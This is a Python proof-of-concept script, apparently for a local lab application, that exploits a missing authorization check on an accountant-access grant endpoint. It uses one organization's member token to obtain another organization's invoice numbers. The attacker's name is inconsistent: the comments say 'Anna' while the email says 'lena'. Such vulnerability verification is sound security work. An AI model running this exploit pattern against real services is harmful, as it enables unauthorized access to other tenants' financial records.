#!/usr/bin/env python3
"""
PoC — Bug 2 (variant of the TaxJar report): IDOR accountant-access grant.

Same bug class as bug 1 (missing object-level authorization), different shape:
the check is missing on the API-key-scoped *grant* endpoint, and the
under-authorized read comes back as the target org's invoice numbers.

Attack flow:
  1. Attacker (Anna Kovacs — a *member* of Contoso Outfitters, ACC-100043)
     authenticates with her own valid API Bearer token.
  2. Attacker POSTs /api/v1/account-access/<VICTIM_ACCOUNT>/grant with her
     own token — she has no membership in the victim org at all.
  3. The server never checks whether the caller is owner/admin of the target,
     so it grants accountant access and returns the victim's invoice list.
  4. The victim's OHE-prefixed invoice number is among the returned values.

Exit 0 = exploit succeeded; non-zero = it failed.
"""
import json
import os
import sqlite3
import sys
import urllib.request

BASE = os.environ.get("LEDGERLINE_URL", "http://127.0.0.1:54563")
LAB_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

VICTIM_ACCOUNT = "ACC-100042"   # Northwind Traders
ATTACKER_EMAIL = "lena.kovacs@contosooutfitters.example"  # Contoso *member*
                                                           # (no Northwind rights),
                                                           # holds a seeded API token


def db():
    return sqlite3.connect(os.path.join(LAB_ROOT, "ledgerline.db"))


def attacker_token():
    con = db()
    row = con.execute(
        "SELECT t.token FROM tokens t JOIN users u ON u.id = t.user_id "
        "WHERE u.email = ? AND t.kind = 'api' LIMIT 1",
        (ATTACKER_EMAIL,),
    ).fetchone()
    con.close()
    if not row:
        print("FATAL: attacker token not found for", ATTACKER_EMAIL)
        sys.exit(2)
    return row[0]


def post_json(url, payload, token=None):
    data = json.dumps(payload).encode()
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    with urllib.request.urlopen(req) as r:
        return json.loads(r.read())


def main():
    con = db()
    attacker_id = con.execute(
        "SELECT id FROM users WHERE email = ?", (ATTACKER_EMAIL,)
    ).fetchone()[0]
    con.close()

    tok = attacker_token()
    print(f"[*] Attacker token (Anna Kovacs, Contoso member): {tok[:12]}...")

    # The variant exploit: grant accountant access to the victim org using a
    # token that has no relationship to that org.
    resp = post_json(f"{BASE}/api/v1/account-access/{VICTIM_ACCOUNT}/grant",
                    {"user_id": attacker_id}, tok)
    print("[*] Grant response:", json.dumps(resp, indent=2))

    if resp.get("status") != "access granted":
        print("FAIL: grant was rejected (bug 2 not exploitable)")
        sys.exit(1)

    invoices = [i for i in resp.get("invoices", []) if i.startswith("OHE_")]
    if not invoices:
        print("FAIL: no OHE-prefixed invoice in response (evidence missing)")
        sys.exit(1)

    print(f"[*] Evidence field (victim inv_no): {invoices[0]}")
    print("OK: bug 2 exploited — cross-org accountant access granted + "
          "invoice data leaked")
    sys.exit(0)


if __name__ == "__main__":
    main()
